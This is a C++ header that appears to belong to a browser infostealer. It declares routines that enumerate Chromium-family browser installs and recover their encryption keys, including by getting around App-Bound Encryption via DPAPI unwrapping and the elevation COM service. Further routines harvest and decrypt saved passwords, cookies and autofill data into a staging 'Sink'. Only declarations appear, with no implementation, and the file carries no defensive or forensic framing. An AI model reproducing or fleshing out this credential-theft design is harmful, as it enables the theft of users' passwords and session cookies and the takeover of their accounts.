#pragma once
#include "common.h"
#include <mutex>
#include <set>

namespace vsp::browsers {

enum class Tier { None, Legacy, AbeDpapi, AbeCom };

struct KeyResult {
    Byte     key;
    Tier     tier = Tier::None;
    std::string note;

    bool ok() const { return key.size() == 32; }
};

struct Target {
    std::wstring name;      // display name, also the raw-artifact folder
    std::wstring user_data; // absolute path, may not exist
    bool         opera_layout = false; // profile == user_data, no subdirs
};

// Shared output surface. Thread safe; called from the chromium and firefox workers.
struct Sink {
    std::wstring root;          // staging directory
    size_t       pass_count = 0;
    size_t       cookie_count = 0;
    size_t       autofill_count = 0;

    void raw_dir(const std::wstring& browser, const std::wstring& profile);
    void password(const std::wstring& browser, const std::wstring& profile,
                  const std::wstring& url, const std::wstring& user,
                  const std::wstring& pass, const std::string& note);
    void cookie(const std::wstring& browser, const std::wstring& profile,
                const std::wstring& host, const std::wstring& name,
                const std::wstring& value, const std::wstring& path,
                i64 expires, bool secure, bool http_only, const std::string& note);
    void autofill(const std::wstring& browser, const std::wstring& profile,
                  const std::wstring& field, const std::wstring& value);
    void note(const std::wstring& line);

private:
    std::mutex mtx_;
    std::set<u64> seen_pw_;
    std::set<u64> seen_ck_;
};

// All known Chromium-family installs, whether present or not.
std::vector<Target> targets();

// Recovers the cookie/password key. Tier A (plain DPAPI on the legacy key),
// tier B (ABE via double DPAPI unwrap), tier C (ABE via elevation COM).
KeyResult recover_key(const std::wstring& user_data, const std::wstring& browser);

// Harvests one install. Never throws; failures are recorded in the sink notes.
void harvest(const Target& t, Sink& sink, const std::wstring& temp_root);

// Decrypts one encrypted column value. Empty result on failure.
std::string decrypt_value(const Byte& in, const KeyResult& legacy, const KeyResult& abe,
                          bool strip_prefix = true);

} // namespace vsp::browsers